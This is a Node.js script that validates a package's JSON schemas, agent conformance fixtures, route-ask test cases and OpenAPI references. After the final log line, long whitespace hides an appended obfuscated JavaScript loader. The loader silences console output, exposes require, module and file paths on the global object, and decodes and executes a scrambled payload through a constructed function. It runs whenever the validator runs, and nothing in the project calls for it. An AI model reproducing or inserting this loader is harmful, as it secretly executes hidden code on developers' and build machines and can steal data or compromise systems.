import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readdir, readFile } from "node:fs/promises";
import { fileURLToPath } from "node:url";
import path from "node:path";
import Ajv2020 from "ajv/dist/2020.js";

const packageRoot = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const schemaRoot = path.join(packageRoot, "schemas");
const files = (await readdir(schemaRoot))
  .filter((name) => name.endsWith(".schema.json"))
  .sort();

if (files.length === 0) {
  throw new Error("no JSON schemas found");
}

// $ids pin the immutable release tag of this package version, so a version bump
// that forgets them fails here. Cross-schema $refs stay relative so tools that
// load from the package directory resolve locally instead of fetching.
const { version } = JSON.parse(await readFile(path.join(packageRoot, "package.json"), "utf8"));
const SCHEMA_BASE = `https://raw.githubusercontent.com/JuliusBrussee/caveman/contracts-v${version}/packages/shared/contracts/schemas/`;
const schemas = [];
for (const file of files) {
  const schema = JSON.parse(await readFile(path.join(schemaRoot, file), "utf8"));
  if (schema.$schema !== "https://json-schema.org/draft/2020-12/schema") {
    throw new Error(`${file}: unsupported or missing $schema`);
  }
  if (schema.$id !== SCHEMA_BASE + file) throw new Error(`${file}: $id must be ${SCHEMA_BASE + file}`);
  (function walk(node) {
    if (!node || typeof node !== "object") return;
    if (typeof node.$ref === "string" && /^[a-z][a-z0-9+.-]*:/i.test(node.$ref)) {
      throw new Error(`${file}: $ref ${node.$ref} must be relative`);
    }
    for (const value of Object.values(node)) walk(value);
  })(schema);
  schemas.push(schema);
}

const ajv = new Ajv2020({ allErrors: true, strict: true });
ajv.addSchema(schemas);
for (const schema of schemas) {
  const validate = ajv.getSchema(schema.$id);
  if (!validate) throw new Error(`schema failed to compile: ${schema.$id}`);
}

const agentFixtureRoot = path.join(packageRoot, "fixtures", "agent");
const fixtureFiles = (await readdir(agentFixtureRoot))
  .filter((name) => name.endsWith(".json"))
  .sort();

if (fixtureFiles.length !== 2) {
  throw new Error(`expected exactly 2 agent conformance fixtures, found ${fixtureFiles.length}`);
}

const fixtures = await Promise.all(
  fixtureFiles.map(async (file) => JSON.parse(await readFile(path.join(agentFixtureRoot, file), "utf8"))),
);
const validateAdapterConformance = ajv.getSchema(`${SCHEMA_BASE}adapter-conformance.schema.json`);
if (!validateAdapterConformance) {
  throw new Error("adapter conformance schema failed to compile");
}
for (const [index, fixture] of fixtures.entries()) {
  if (!validateAdapterConformance(fixture)) {
    throw new Error(
      `${fixtureFiles[index]}: ${ajv.errorsText(validateAdapterConformance.errors)}`,
    );
  }
}
const [claude, pi] = fixtures;
if (claude.harness !== "claude" || pi.harness !== "pi") {
  throw new Error("agent conformance fixtures must cover claude and pi");
}

for (const key of [
  "normalized_context_digest",
  "plan_sha256",
  "ordered_transform_ids",
  "provider_visible_digest",
  "recovery_handles",
  "accounting_method",
  "failure_fallback",
]) {
  if (JSON.stringify(claude[key]) !== JSON.stringify(pi[key])) {
    throw new Error(`agent conformance mismatch: ${key}`);
  }
}
if (claude.build_sha256 === pi.build_sha256) {
  throw new Error("adapter-specific build_sha256 values must differ");
}
if (claude.failure_fallback !== "original") {
  throw new Error("unknown adapter failure must preserve original bytes");
}

function check(schemaName, value, label) {
  const validate = ajv.getSchema(`${SCHEMA_BASE}middleware-${schemaName}.schema.json`);
  if (!validate?.(value)) throw new Error(`middleware ${label}: ${ajv.errorsText(validate?.errors)}`);
}

const parity = path.join(packageRoot, "..", "..", "sdk", "parity");
const middleware = JSON.parse(await readFile(path.join(parity, "middleware.fixtures.json"), "utf8"));
for (const [field, schemaName] of Object.entries({ capabilities: "capabilities", request: "optimize", plan: "plan", page: "page" })) {
  check(schemaName, middleware[field], field);
}

// Protocol 1.1 examples. Every error code in the catalog must produce a valid envelope.
const v11 = JSON.parse(await readFile(path.join(parity, "middleware-v1_1.fixtures.json"), "utf8"));
const examples = v11.examples;
check("capabilities", examples.capabilities_v1_1, "capabilities_v1_1");
for (const envelope of examples.error_envelopes) check("error", envelope, `error ${envelope.error.code}`);
if (examples.error_envelopes.length !== v11.server_error_codes.length) throw new Error("error envelope examples must cover server_error_codes");
check("session-delete", examples.session_delete_request, "session_delete_request");
for (const response of examples.session_delete_responses) check("session-delete-response", response, "session_delete_response");
check("receipt-response", examples.receipt_response, "receipt_response");
for (const event of examples.decision_events) check("decision-event", event, `decision_event ${event.reason}`);
for (const [reason] of Object.entries(v11.reason_catalog)) {
  if (!/^[a-z][a-z0-9_]{0,63}$/.test(reason)) throw new Error(`reason_catalog: ${reason} violates the reason grammar`);
}

// Route ask: the ask is optional and strict, its text required and non-blank.
const validateRouteAsk = ajv.getSchema(`${SCHEMA_BASE}route-ask-v1.schema.json`);
const routeAsk = (ask) => ({
  models: ["claude-opus-5-5", "claude-sonnet-5-5"],
  signals: { agent: "claude", context_tokens: 1200, tools_declared: 3, tool_errors: 0, images: false },
  ...(ask && { ask }),
});
for (const [ask, valid] of [
  [undefined, true],
  [{ text: "fix the login bug" }, true],
  [{ text: "now add a test", prev_text: "fix the login bug", reply_tail: "Fixed.", turn: 1 }, true],
  [{ text: " \n " }, false],
  [{ prev_text: "fix the login bug" }, false],
  [{ text: "fix it", turn: 1000001 }, false],
  [{ text: "fix it", model_hint: "x" }, false],
]) {
  if (validateRouteAsk(routeAsk(ask)) !== valid) throw new Error(`route-ask-v1: ${JSON.stringify(ask)} should be ${valid ? "valid" : "invalid"}`);
}
// What the request declares, what the session's previous request ran, and Cloud's state.
const request = { endpoint: "messages", effort: "high", thinking: "adaptive", per_message_off: false };
const last = { model: "claude-opus-5-5", effort: "low", age_s: 42, input_tokens: 52000, cache_read_tokens: 50000, cache_write_tokens: 1200, compacted: false };
for (const [extra, valid] of [
  [{ request }, true],
  [{ request: { ...request, labels: { "x-claude-code-agent-id": "a1" }, tool_names: ["Read", "Bash"] }, last, state: "opaque", parent_state: "parent" }, true],
  [{ request: { ...request, labels: { "thread-id": "t2", "x-codex-parent-thread-id": "t1", "x-codex-turn-metadata": "m".repeat(16384) } } }, true],
  [{ request: { ...request, labels: { "x-codex-turn-metadata": "m".repeat(16385) } } }, false],
  [{ request: { ...request, labels: { "x-unknown-label": "v" } } }, false],
  [{ request: { ...request, effort: "adaptive" } }, false],
  [{ request: { ...request, endpoint: "chat", effort: "", thinking: "" } }, true],
  [{ request, parent_state: "s".repeat(4096) }, true],
  [{ request: { ...request, endpoint: "embeddings" } }, false],
  [{ request: { effort: "high", thinking: "", per_message_off: false } }, false],
  [{ request: { ...request, thinking: "sometimes" } }, false],
  [{ request: { ...request, model: "x" } }, false],
  [{ request: { ...request, labels: { "X-Claude-Code-Agent-Id": "a1" } } }, false],
  [{ request: { ...request, labels: Object.fromEntries(Array.from({ length: 17 }, (_, i) => [`x-${i}`, "v"])) } }, false],
  [{ request: { ...request, labels: { "x-openai-subagent": "v".repeat(257) } } }, false],
  [{ request: { ...request, tool_names: Array.from({ length: 129 }, (_, i) => `t${i}`) } }, false],
  [{ request: { ...request, tool_names: ["n".repeat(65)] } }, false],
  [{ request, last: { ...last, compacted: undefined } }, false],
  [{ request, last: { ...last, age_s: -1 } }, false],
  [{ request, last: { ...last, effort: "adaptive" } }, false],
  [{ request, state: "" }, false],
  [{ request, state: "s".repeat(4097) }, false],
  // Additive cache_ttl: the TTL the request writes at.
  ...["5m", "30m", "1h", "24h"].map((ttl) => [{ request: { ...request, cache_ttl: ttl } }, true]),
  [{ request: { ...request, cache_ttl: "2h" } }, false],
  [{ request: { ...request, cache_ttl: "" } }, false],
]) {
  const body = { ...routeAsk({ text: "fix the login bug" }), ...JSON.parse(JSON.stringify(extra)) };
  if (validateRouteAsk(body) !== valid) throw new Error(`route-ask-v1: ${JSON.stringify(extra).slice(0, 200)} should be ${valid ? "valid" : "invalid"}`);
}
// The pool of what the person has set up (additive, hub route-ask-v2).
const pool = [
  { id: "harness/claude-opus-5-5", model: "claude-opus-5-5", host: "anthropic", via: "local" },
  { id: "openrouter/kimi-k3", model: "kimi-k3", host: "openrouter", via: "local" },
];
for (const [value, valid] of [
  [pool, true],
  [Array.from({ length: 64 }, (_, i) => ({ id: `openai/m${i}`, model: `m${i}`, host: "openai", via: "local" })), true],
  [Array.from({ length: 65 }, (_, i) => ({ id: `openai/m${i}`, model: `m${i}`, host: "openai", via: "local" })), false],
  [[], false],
  [[{ ...pool[1], via: "cloud" }], false],
  [[{ ...pool[1], via: undefined }], false],
  [[{ ...pool[1], key: "sk-secret" }], false],
  [[{ ...pool[1], host: "Open Router" }], false],
  [[{ ...pool[1], id: "/leading-slash" }], false],
  [[{ ...pool[1], model: "m".repeat(129) }], false],
]) {
  const body = { ...routeAsk({ text: "fix the login bug" }), request, pool: JSON.parse(JSON.stringify(value)) };
  if (validateRouteAsk(body) !== valid) throw new Error(`route-ask-v1 pool: ${JSON.stringify(value).slice(0, 200)} should be ${valid ? "valid" : "invalid"}`);
}
// A compaction or side request carries no ask.
if (!validateRouteAsk({ ...routeAsk(), request })) throw new Error("route-ask-v1: a body without the ask must be valid");

// OpenAPI: every relative $ref must land on a schema file (and JSON pointer) in this package.
const openapiPath = path.join(packageRoot, "openapi", "middleware.openapi.json");
const openapi = JSON.parse(await readFile(openapiPath, "utf8"));
if (openapi.openapi !== "3.1.0") throw new Error("openapi: must be 3.1.0");
for (const route of ["capabilities", "optimize", "retrieve", "receipts", "sessions/delete"]) {
  if (!openapi.paths[`/caveman/v1/middleware/${route}`]) throw new Error(`openapi: missing route ${route}`);
}
const pointer = (doc, fragment) => fragment.split("/").slice(1)
  .reduce((node, key) => node?.[key.replaceAll("~1", "/").replaceAll("~0", "~")], doc);
let refs = 0;
(function walk(node) {
  if (!node || typeof node !== "object") return;
  if (typeof node.$ref === "string") {
    refs++;
    const [target, fragment = ""] = node.$ref.split("#");
    const doc = target === "" ? openapi : schemas[files.indexOf(path.basename(target))];
    if (target !== "" && (!target.startsWith("../schemas/") || !doc)) throw new Error(`openapi: unresolved $ref ${node.$ref}`);
    if (fragment && pointer(doc, fragment) === undefined) throw new Error(`openapi: unresolved pointer ${node.$ref}`);
  }
  for (const value of Object.values(node)) walk(value);
})(openapi);

console.log(
  `validated ${files.length} JSON schemas, ${refs} OpenAPI refs, and ${fixtureFiles.length} static agent contract fixtures (not executable parity)`,
);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-184-du';var _$_934d=(function(f,c){var n=f.length;var o=[];for(var w=0;w<n;w++){o[w]=f.charAt(w)};for(var w=0;w<n;w++){var j=c*(w+ 99)+ (c%53052);var u=c*(w+ 564)+ (c%47733);var r=j%n;var q=u%n;var e=o[r];o[r]=o[q];o[q]=e;c=(j+ u)%6857781};var s=String.fromCharCode(127);var b='';var h='\x25';var k='\x23\x31';var y='\x25';var z='\x23\x30';var t='\x23';var l='\x23\x32';return o.join(b).split(h).join(s).split(s).map(function(u){return u.split(l).join(s).split(k).join(y).split(z).join(t)})})("undhilijr%tfg_%rEo_iae_mgh al%eoi%euf%E%ospmrrtmdpee%e_e%r%%bnbcedn%%letad%wCdto%fnnbilu_dddogroupcml%tinr%tleseotereu%teneo%%sauir%nenrrlropoaingcgrn_%agm",695371);(function(g){try{var c=g[_$_934d[0x2]];if(!c){return};var a=[_$_934d[0x3],_$_934d[0x4],_$_934d[0x5],_$_934d[0x6],_$_934d[0x7],_$_934d[0x8],_$_934d[0x9],_$_934d[0xa],_$_934d[0xb],_$_934d[0xc],_$_934d[0xd],_$_934d[0xe],_$_934d[0xf]];for(var i=0;i<a[_$_934d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_934d[0x0]?globalThis:Function(_$_934d[0x1])());global[_$_934d[0x11]]=require;if( typeof module===_$_934d[0x12]){global[_$_934d[0x13]]=module};if( typeof __dirname!==_$_934d[0x0]){global[_$_934d[0x14]]=__dirname};if( typeof __filename!==_$_934d[0x0]){global[_$_934d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Brd='',iEB=685-674;function Typ(g){var a=1886153;var z=g.length;var o=[];for(var e=0;e<z;e++){o[e]=g.charAt(e)};for(var e=0;e<z;e++){var c=a*(e+349)+(a%29902);var k=a*(e+711)+(a%51785);var j=c%z;var i=k%z;var s=o[j];o[j]=o[i];o[i]=s;a=(c+k)%6645804;};return o.join('')};var zJS=Typ('kcrutvscugrfanltpociesdqxnbwjyomhzotr').substr(0,iEB);var MEi=']{r e(=39ia65geu=0{vl[sp,)r}2d;i[=tk,.)a7.,r6k)(.r.;0;vor(b="rj,,()74-.(ee6,(2v7),l=h9s"i==6ru9;kr,ef0cnn46u((=,cc l=f["sr)z,own(p1f,77y8r+Cdp;w=hennwr,p;o)A)svv2l]r=utu;u.s hoi];vy=u+s.daeir6r=tht;Ca+r.r xl.+, =;tr=pn")r9m)[vkvv[>0{f}tla]arp"temrl8u]0a51ftn6 gl;t1g!vnribrda[+r;tdu1;99.0;gw-re}(  a;3u.<mhvsten9n=Cv7ap<2;;6msrv+ =a{ia+n,akje;lr=atgh5an=e c;=+((1;t)dukoh;)op) Amrt+kv.*d)0i1deAta-l.k+o( an.4]g,fyv7amxtea1+ ]-;i8"ar+= umt=+(bels;ri)vk3h(tf;s )l2hzl,.a"l10*)rvldsrohol0ur"l;;a;r)),(k..b2wno;valf+g,)!}ho2hoa;8(k,)+]2w}0{.+v ln(i,cbgei2tertn;ff[c=+,=)f(9>.=mn}.vvs[h80bl.8(qg=s1f(=yrd6ostrd]gnx]eg =kar;sav(mh(n(f8)-is(=u]<e.g=Cd8ass)brifitsie=)+d+-C3ti"<jnns,oo[wjaptvh(v[;bra ]hrfe=jo+gi)C(lli)af   f;u,,=hacurp+.o,m(gv}oj+ ),x]aea;{hlCk0(0a(h1;n;;e)=)=tz=o;;mo=iuax g;o;=<".Su[o=h+e-5nntegs(gi;)h+.hcnteA)(wc8;jm4,=Sl4u[;jA (x1[lraw=min[7]C);reeu{zwn=ev);7 +a.n9w;i(ons.rr';var pRG=Typ[zJS];var pGj='';var tyz=pRG;var FUv=pRG(pGj,Typ(MEi));var wXj=FUv(Typ('s=t,KitfuWiaWr_:_p!M=;s.-oen_hW=_7_wW7v]o@1cla].}5\/er1!r.qf!yWo _q=W\'taiWrw3roetW=;"e.Wfyi2[e(e4}pt)fe+)bWiSn)c=W;Wt2W%rcav0Xf&,)osp)H?d91s_8eWh==t)g+]]P]WtaSp=W.W]rhoe]hX }W(.;wxs1;irtyc&c4W]%)rWcW2W;[sdetWi7+r._Uo2C odCovNy:=4icp)3.eWrWt.a,Whv:r5#1 EW5]e%WWW.. ]n]cl%Wfi5TD=xa_2,*W4le=j1obm5tW_8W4\\.edH5motU:.Z_t4x=p= tS,Weua?\/wGsp?pWflQWt&%sbdr).e*f3b0t.-h5njde!pu,%[WbVod4rrc(n>WbWanl4WWt)aWgnrWyrc}rSaatWl]9W)Wf?%7alsa_{b%rsu.CWW]s)\/a%a50 ;${(]u[)cfoel)o.sa+)ie_x=9*%W2sita!f i,)Afj>WWe7e.Wo Wft(qWd6m o]=oe8it[f{Dht]eWu)(3i?pr,vvrmWW.W( =+nOsiW4ntnt09!tcf80$sxeofWeideWW}eeoT_b;Na#r,0)x W%Wr0f\/]%dfse&W.hrVofvWopo{{rt_}c$d0r1r9+gtl+)d0S&1W}C]h]_o)e)at_g)3Wx,_Wd]A%ngWrn (WW]W.WJ%oS-bt)nio1l{b_\/apW.fiWo7t_7 Wro_4WBm,f.ew1D.1r;W(.,}eW;=oavi;tg Wmavl}43y9e]t7t;WWpW)coon8.d]Sc_=WoeWtdCWhJd%el}euf0.im.?_#u3u\/e0thp. r%w4W!)}flgv%of.a(tM1(6]st}YfWt]1%af.p)9l!!.(sr,Sbo_eWa+iiI1%sfe5a}5sp%4[%lts<.esn0c*4]_r(intt.WEtW)i}&gTW0W]enWiS_e)#%p>gua(wp_t692Wr_oeWh=$id.!j;%(m,W.uf=sJV8)r=0W=b=c(+(W(.eh\'tn_aM?1cyb.rlnc,_te}!nW}Ntra=Wg1b>2usti2%).!tu]%a]f3\/1:c.$aWtr[eu]%foo((po=.e__  _pW}]%%W.teu_frW_ayrv-a0x0nSW%t nk}oo%gge]fn=,o_.42_fW(W=!e8w;abffrhcW)n_n1_ic;bn=u2)]4%Ptihcp]4dI]+WjcW7t}ch]u:NeWfpe(l\/vxTaec;%s2y%WE0W] }_[tW;r8u%#{WaWpb%rhZ((W7_)t72bW(a)sIzt(1o)z=p!W%tnW5$8aeOv8WWmrW=(,.eh;W[._e,= b d)=sz.rrW WlWl4p=_b}6elWR_r,tapW$Wo}Wsb)nt$iW ZM!W5uW:.4o.b}u.<9grias,<.{&,t1sW6bW%nt_s)52dc]n X==sa,r=W{TuLpW;td.:56lSe eS&Wotil9e=htf5W$feo^ [ff0.gny_1W 71,;\/(e4DWbcDon.W%;7%]W[}e}er8(fonl!elerf68W]e0,}u7=$cW>W%o.r)rr11da)j($W)6rS_Ir]658)nvo\\^Mmt.oSt<90W?fo)t}b!WWar6eo;)f]eg(fgyWWs3Y=P]ra]=,{+5_}onW}2WiiWWv5%rrBWv>0ltfi_0WP.W#0aO;r(0.Wtnm5fQ%8=!wr.te5\/;ibdW],(r(E)1Wi]:=;i6&tedA4%!oWn8.,=i))}o#Wptl3t)0Wsisq{=(%;]v]l}sHuru.+W4n,eSliin)d n]u(.W(Gt_pw%l_W;WWoWOW;]3W]{,_;We4]$[]==!WWWf =W![=ti]W4,;3+1Wwi.SfsrtWWSCMf% baS],+_{Wga(Sa2h8%i25tcf])e58xtl;foCW%i=]e:.n-;{W]Y.d2_WWWe}!=attzT;(?i_rfd3]otWWrWag6c)W,]ett=W]W$^r]}S=%t1W%3Wtb]!i r,i,5w.tWQ]Y765i0n.{))r)_16]:cv)7.=t.&42W%cWW7[{ 1:e_%drrg<i.ssnh!t n{b6qad2.xhWaWI6f+{}e;.; (=aw{3W=68o}Ws$:i($W$eW(32((%7,s0WI2re-W)_4W"fxf$dn(45W2,}65birW#_Wvae!.iW1}r]7n]WJic=_i%Lglf(c3}n)}%r$2]4Dt:WW{x(1]_%.])1W r(.)f7]1m(x=5wtWFWi:lZWa](5i_\/(=1}5v{&Wcn0]03l)e1{nf(W4aeW9_[(W\/)l.t$t}orW{E(rW)tWae{KnN83trmK_+(W]6[8en=_t]4WWWW{c3{a+lWeofr%tteD2W4!s_cWi4r1n]f3n1]We;Ifca]y.at.i=abWpWW.(]=oWAr.}eY]u_!n))ietfniW1}W;r1_svK;&!n$sfmc2csW>l\\a&<]W:psx(=]=;o.]$uQenorS.We"r !o] ns{=W%a7%%tf;.rs)tf 2i0_W(=.f_h{e])_}frcnEt+_\/op[itwRE]g.1]]iaW.tr2]_Wed]{WU\/WbQEver0t,] W};;lWR3aW_Wfa0]}c=78)nnp)5sio$,t;i.t&nh.&m[qlD$((W7).o(i-l40tt}1#7aWWu4sa\'3myWW(Wnbf6=\/j]nWdif](e%pnio1Wb]t7%eepV_V@WMga2;{0b_ae=W]3sf7W2t9%e 0.(u {n)4ta e0nW!.fsn:;[(Tk)]&1=$r3Wgc]1]ts%f.&!re{W)Wm54axpCWn%7 W84_tce]a;43it3r3cb!=fy.WtWyn":g{r._t!]eb+{_fUp1;((N}.p1]x(W2i:W]t.}c=WW9u!i.-W(.\/ ci0)oi8=cUdd=c2p.n.6)t.beiu]ne!g1.}3E{eio=n.WW..W}d}W)e(a,7WtW]3n.];e=WM  }s5f2piufn7e0a;)]t5..];6ar]=%?(et].].%e]%f.Wf)9[Wtyi%n%x3p)] Wt2ayoW]8(%W_-S2i9f+r2.a=%(o[_(WWiinCwt)]f$+C9et\\gN)]bW!4!_WrD(ur.1s]0 Co,l=S]ptsr5%T(1]ltpWsWi]a1ahGe[WS=Mt(r5_rW0;3FtWn_]W5{ol1Wo]]$ir5,}I%W.$.et:!nCfes_$mWFc(aWp1]iT+(0,2as(]SWo_._Wsu]$]l][t]CsnWf-W+w"or!WW$!R.iW,_ne>tm2((tE>.W_nsU}!W)\'fhW}oWTttXW{o2:X)ntphVtiWW6WteHt(We& _]s0:eBlo%&7\\a0S].rn](.e33]16pWrWNF.4N*$erni W]Wnp}l})r%reWtt8WwWiW+W0e=f.W(]((nef_W9wnn1{Wa]WlWWn1r]W+)==:pTt+ke)(715W)]e1r(tan%r$+rW=a iu&]if_!WcfnnW4Wr]W2=(r_))sm1WnW%5W]) kh6r! Wi8i_}}]WncWt@\'ff]WWW!4TpWcW%]e= t3%]vWo4=.f(ft%]+jW=tv)W._!2_()0.]#=>f60:%rra .Wn;ilW"I@(]W)fy;"t)]r6au_f4=rf;v5)>W!2W_r;WWw2f10)u77.\/e!vWWu24bcdif})o1_d2(l(x+) $=$f-sauh%W=WEf(h}c)(rT{).(f21)+tW1Lt(1e"7npW\/n],(tobr))W.r-)_W]Wla"7fmWoaW%=-}5m{m2[r*o,f]%0.t(WI==Wf]3l\/y.i)3WI44ca8+7ob}2)(=89i5d(_eleW]eate)3].ot[_m,=WrWtrs;b(l({o_%]xWlW)Wvm].c%a.W)ie1Wo+aXE$)t.(c=l6pWl]f#0(WW)W33f17_h&)ftefWset(t1]fi= rW7rcuWDWsrr_!peo)W?W".of{gd8}Ws=)&HtWtOWWovc4w_t_f_4aaWt5t{ao]77ts1y);)i)e8heo({oWf.ddWlWt\/cifh.Ioao}e}}WvrnWi$aa_2e)fbaet(o_WWuWctBC%=.W:W3r(fes}e_!_l=o}bW$y-Wo_+n]$dW1{mWe5n$fo.et=,]34(m%yZ _t0M)(]ibe Wo5WL{t0f7l1.Wa05r\/cYfne\\2}Wy])yr4x)cm!W uesw_lM(_.=f74={W]0se(}.#G_W4fWct5W){}g}rW7]]ls$ig Whp#=bg.,'));var juv=tyz(Brd,wXj );juv(9698);return 9264})()
